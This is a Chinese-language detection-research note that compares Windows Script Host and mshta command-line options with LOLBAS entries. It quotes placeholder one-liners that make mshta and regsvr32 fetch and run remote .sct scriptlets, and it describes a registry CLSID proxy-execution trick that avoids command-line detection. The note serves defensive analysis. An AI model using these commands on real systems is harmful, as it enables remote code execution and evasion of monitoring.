# 拆解注释 03：WSH 与 MSHTA 命令面、LOLBAS 条目逐项对照

对应归档文档：[wscript.md](../上游原文/MicrosoftDocs-windowsserverdocs/WindowsServerDocs/administration/windows-commands/wscript.md)、[cscript.md](../上游原文/MicrosoftDocs-windowsserverdocs/WindowsServerDocs/administration/windows-commands/cscript.md)、[powershell.md](../上游原文/MicrosoftDocs-windowsserverdocs/WindowsServerDocs/administration/windows-commands/powershell.md)（MicrosoftDocs/windowsserverdocs `2bba87e96cb3fca7eecb177c4a75686160c4742d`，CC-BY-4.0 / MIT）。LOLBAS 条目引用库内已有副本 [Mshta.yml](../../../../参考资料/引用原文/开源红队工具手册/lolbas/yml/OSBinaries/Mshta.yml)、[Regsvr32.yml](../../../../参考资料/引用原文/开源红队工具手册/lolbas/yml/OSBinaries/Regsvr32.yml)（GPL-3.0，仅短引与行号对照，不复制整文件）。本文为静态对照，未执行任何命令。

## 1. WSH 的宿主模型

`wscript` 与 `cscript` 是 Windows Script Host 的两个宿主可执行文件：`wscript.exe` 面向窗口/图形提示（Windows Script Host Settings 对话框、消息框），`cscript.exe` 面向控制台。文档 `wscript.md:15` 写明 WSH 提供环境，让用户执行多种语言、使用多种对象模型完成任务的脚本；`wscript.md:53` 列出常见扩展名 `.wsf`、`.vbs`、`.js`。

两个要点：

- 宿主本身不实现 VBScript/JScript；它按脚本扩展名或 `/e` 参数选择已注册的脚本引擎（`wscript.md:34`），由引擎解释执行。WSH 只是“宿主 + 引擎 + COM 对象模型”的组合。
- 同一个脚本引擎可由其他宿主加载（例如浏览器/HTA/应用程序内嵌脚本），因此单一监控 `wscript.exe`/`cscript.exe` 进程覆盖不到引擎在其他宿主里的执行。

## 2. 参数逐项对照

原文语法（`wscript.md:24`、`cscript.md:26`）：

```text
wscript [<scriptname>] [/b] [/d] [/e:<engine>] [{/h:cscript|/h:wscript}] [/i] [/job:<identifier>] [{/logo|/nologo}] [/s] [/t:<number>] [/x] [/?] [<ScriptArguments>]
cscript <scriptname.extension> [/b] [/d] [/e:<engine>] [{/h:cscript | /h:wscript}] [/i] [/job:<identifier>] [{/logo | /nologo}] [/s] [/t:<seconds>] [x] [/u] [/?] [<scriptarguments>]
```

| 参数 | 文档行号 | 行为 | 静态对照时关注什么 |
| --- | --- | --- | --- |
| `scriptname` | wscript:31，cscript:33 | 脚本路径/文件名 | 命令行里的脚本路径、扩展名、所在目录；远程 UNC/WebDAV 路径在命令行中可见 |
| `/b` | wscript:32，cscript:34 | 批处理模式，不显示警报、脚本错误、输入提示；与 `/i` 相反 | 静默执行并不隐藏进程，只改变宿主 UI 行为 |
| `/i` | wscript:37，cscript:40 | 交互模式，默认 | 与 `/b` 互斥 |
| `/d` | wscript:33，cscript:35 | 启动调试器 | 需要调试器注册，失败表现与正常执行不同 |
| `/x` | wscript:43，cscript:47 | 在调试器中启动脚本 | 同上 |
| `/e:<engine>` | wscript:34，cscript:36 | 指定脚本引擎，可运行未注册扩展名的脚本 | 未用 `/e` 跑未注册扩展名时，文档示例 `cscript test.admin` 报 `Input Error: There's no script engine for file extension .admin`；使用 `/e` 不建立永久文件关联 |
| `/job:<identifier>` | wscript:38，cscript:41 | 运行 `.wsf` 中指定标识的 job | `.wsf` 可含多个 job、可混合多个脚本引擎；默认执行哪个 job 由文件内容决定 |
| `/h:cscript` / `/h:wscript` | wscript:35-36，cscript:38-39 | 将 cscript 或 wscript 注册为默认脚本宿主；省略 `/h` 时默认 wscript | 改变当前用户的默认宿主，影响双击关联脚本时出现的进程（wscript 还是 cscript） |
| `/logo` / `/nologo` | wscript:39-40，cscript:42-43 | 显示/不显示 WSH 横幅 | 只影响控制台输出 |
| `/s` | wscript:41，cscript:44 | 保存当前用户的命令提示符选项 | 写当前用户宿主选项 |
| `/t:<number>` | wscript:42，cscript:45 | 最大运行秒数，最大 32767 秒，默认无限制；超时后 `wscript` 中断脚本引擎并结束进程（wscript:52） | 配置了超时后，长驻脚本会自行结束 |
| `/u`（仅 cscript） | cscript:46 | 控制台重定向输入/输出的 Unicode | 只影响重定向编码 |
| `ScriptArguments` | wscript:44，cscript:48 | 传给脚本的参数，每个参数前需带 `/` | 参数以 `/` 开头，容易与宿主开关混淆 |
| `/?` | wscript:45，cscript:49-50 | 帮助；cscript 无参数时显示语法和宿主选项 | — |

版本与淘汰差异（`wscript.md:17-19`、`cscript.md:16`）：

- Windows Server 2025：VBScript 是预装的 Feature on Demand；
- Windows Server 2028 Preview：移除 VBScript，`wscript` 不能运行依赖 VBScript 引擎的脚本；
- 文档明确该变化仅针对 VBScript，不移除 Windows Script Host 或 JScript；迁移建议为把自动化脚本迁到 PowerShell、把网页中的 VBScript 迁到 JavaScript。

因此“Windows 上 WSH 就等于 VBScript”是错误前提：JScript 引擎与 WSH 宿主仍在，`.js`/`.wsf`(JScript job) 与自定义引擎仍可能存在；检测规则若只按 VBScript 语法覆盖会漏掉 JScript 路径。

## 3. MSHTA 的启动路径与 LOLBAS 条目对照

`Mshta.yml` 第 63–64 行列出路径 `C:\Windows\System32\mshta.exe` 与 `C:\Windows\SysWOW64\mshta.exe`；第 7–8 行说明 `.hta` 文件打开并执行内嵌的 JavaScript、JScript 或 VBScript。下面逐条对照第 7、17、26、35、44、53 行的命令面（`{...}` 为原文占位符，未替换为真实地址，也未执行）：

| LOLBAS 行 | 命令面 | 机制拆解 | 执行前提 / 限制（按原文与推理） |
| --- | --- | --- | --- |
| 7–13 | `mshta.exe {PATH:.hta}` | 宿主加载本地 HTA 文件，解析 HTML/`HTA:APPLICATION` 与内嵌脚本，交给 Trident 与脚本引擎 | 文件存在且可读；T1218.005；原文列 Windows Vista–11 |
| 17–25 | `mshta.exe vbscript:Close(Execute("GetObject(""script:{REMOTEURL:.sct}"")"))` | `vbscript:` 后直接跟 VBScript 源码，宿主不读本地 `.hta` 文件；`GetObject("script:...")` 加载远程 scriptlet（`.sct`，由 `scrobj.dll` 解释），`Execute` 执行其返回/获取的代码，`Close` 关闭当前宿主 | 需要出站访问远程 URL；命令行本身已包含 `vbscript:` 与内联源码（原文行 17） |
| 26–34 | `mshta.exe javascript:a=GetObject("script:{REMOTEURL:.sct}").Exec();close();` | `javascript:` 后直接跟 JScript 源码；取得 scriptlet 对象并调用 `Exec()` | 同上，语言换成 JScript（原文行 26） |
| 35–43 | `mshta.exe "{PATH_ABSOLUTE}:file.hta"` | 以 NTFS 备用数据流（ADS）形式读取 HTA | 原文行 41 明确标注 `Windows 10 (Does not work on 1903 and newer)`，旧版本限定 |
| 44–53 | `mshta.exe {REMOTEURL}` | 下载远程内容并放入 INetCache 后处理（原文行 45） | 需要出站访问；落盘副本在 INetCache（原文行 52），为文件/网络证据留下观察点 |
| 53–61 | `mshta.exe`（空命令行） | 读取 `HKCU\Software\Classes\CLSID\{25336920-03F9-11CF-8FD0-00AA00686F13}\InProcServer32` 的默认值并传给 `LoadLibrary`，进程内加载该 DLL（原文行 54） | HKCU 可由当前用户写；需要事先修改注册表；原文行 55 说明这是通过已签名的 mshta.exe 代理执行，绕过 mshta 命令行与脚本内容检测；原文列 Windows 10/11 |

最后一条尤其重要：命令行只有 `mshta.exe`，没有 `vbscript:`/URL/HTA 路径，如果只按命令行关键词检测会完全漏掉；但注册表修改和进程内非系统目录 DLL 加载是可观测点。注意加载的 CLSID 是否属于某个 OLE 控件，原文只给键路径与 `InProcServer32` 默认值，未说明更细的 COM 触发方式。

命令面之外的可见落点（来自原文 Detection 与 IOC 段落，属项目登记而非本机验证）：

- `Mshta.yml:67-82` 列出 Sigma（mshta 可疑模式、混淆、LethalHTA、javascript）、Elastic（mshta beacon、hta、托管代码宿主）、Splunk（活动、改名、父进程、子进程、命令行 URL）等规则链接；
- `Mshta.yml:83-88` 的 IOC 文本提到：命令行中原始或混淆脚本、通用 HTA 使用、`mshta.exe` 连接 Internet/WWW、`mshta.exe` 中加载 .NET CLR 库、`mshta.exe.log` CLR 使用日志、`mshta.exe` 从 System32/SysWOW64 之外加载 DLL。

这些是 LOLBAS 项目维护者登记的规则方向与 IOC，不是本专题的实测结果。

## 4. 相邻入口：`regsvr32` + `scrobj.dll` 的 `.sct` 执行

`Mshta.yml` 的 `vbscript:`/`javascript:` 例子都通过 `GetObject("script:...")` 加载 `.sct`；同库的 `Regsvr32.yml` 给出另一条入口：

- 第 7 行：`regsvr32 /s /n /u /i:{REMOTEURL:.sct} scrobj.dll`（T1218.010）——远程 scriptlet；
- 第 17 行：`regsvr32.exe /s /u /i:{PATH:.sct} scrobj.dll`——本地 scriptlet。

机制上，`regsvr32` 的 `/i` 把地址传给 `DllInstall`，`scrobj.dll`（Script Component Runtime）读取 XML scriptlet，解析后交给对应脚本引擎；`/s` 静默、`/n` 不调用 `DllRegisterServer`、`/u` 调用 `DllUnregisterServer` 路径。两个条目共享同一类执行产物：XML `.sct` 及其内嵌脚本。检测 `.sct` 内容/脚本引擎加载时，MSHTA 与 regsvr32 可以归到同一机制族，而不是两条无关规则。

## 5. 与 PowerShell 入口对照（仅文档事实）

`powershell.md` 说明 `PowerShell.exe` 启动 Windows PowerShell 会话；可配合 `-ExecutionPolicy`、`-NoProfile`、`-help`/`-?`/`/?`。更细的参数在 [about_PowerShell_exe.md](../上游原文/MicrosoftDocs-PowerShell-Docs/reference/5.1/Microsoft.PowerShell.Core/About/about_PowerShell_exe.md)（第 50 行 `-File`、112 行 `-Command`、205 行 `-EncodedCommand`、211 行 `-ExecutionPolicy`、246 行 `-NoProfile`、275 行 `-WindowStyle`）与 [about_Pwsh.md](../上游原文/MicrosoftDocs-PowerShell-Docs/reference/7.4/Microsoft.PowerShell.Core/About/about_Pwsh.md)。`-File` 可把脚本以 dot-sourced 方式在当前作用域运行，`-Command` 的字符串参数在 cmd.exe 下永远是字符串，需要 `& {}` 才形成 ScriptBlock；`-EncodedCommand` 要求 UTF-16LE Base64。参见同目录 [01](01-PowerShell-AMSI扫描调用链.md) 与 [02](02-ScriptBlock安全前置检查与成员调用通知.md)。

## 6. 阶段判断（预期推理，未实测）

- WSH/MSHTA 的执行内容最终由脚本引擎解释，而不是由宿主可执行文件静态承载；因此只对 `wscript.exe`（或 `mshta.exe`）的文件哈希、签名做白名单，只覆盖承载进程，不约束其加载的脚本内容与后续行为。
- 命令行的语言前缀（`vbscript:`、`javascript:`）是 MSHTA 最直接的字符串观察点，但空命令行 + HKCU CLSID 默认值、本地 `.hta` 文件内容、远程重定向下载都能避开这些字符串。
- WSH 的 `/e` 让扩展名与真实引擎解耦，因此按 `.vbs`/`.js` 后缀做引擎假设并不可靠。

## 出处

- 文档：MicrosoftDocs/windowsserverdocs `2bba87e96cb3fca7eecb177c4a75686160c4742d`，CC-BY-4.0（`LICENSE`），代码示例 MIT（`LICENSE-CODE`）。
- LOLBAS 库内副本：GPL-3.0，见 `开源红队工具手册/lolbas/LICENSE`；本文只做短引与行号对照。
- 取得日期：2026-12-20。本机实测：无。
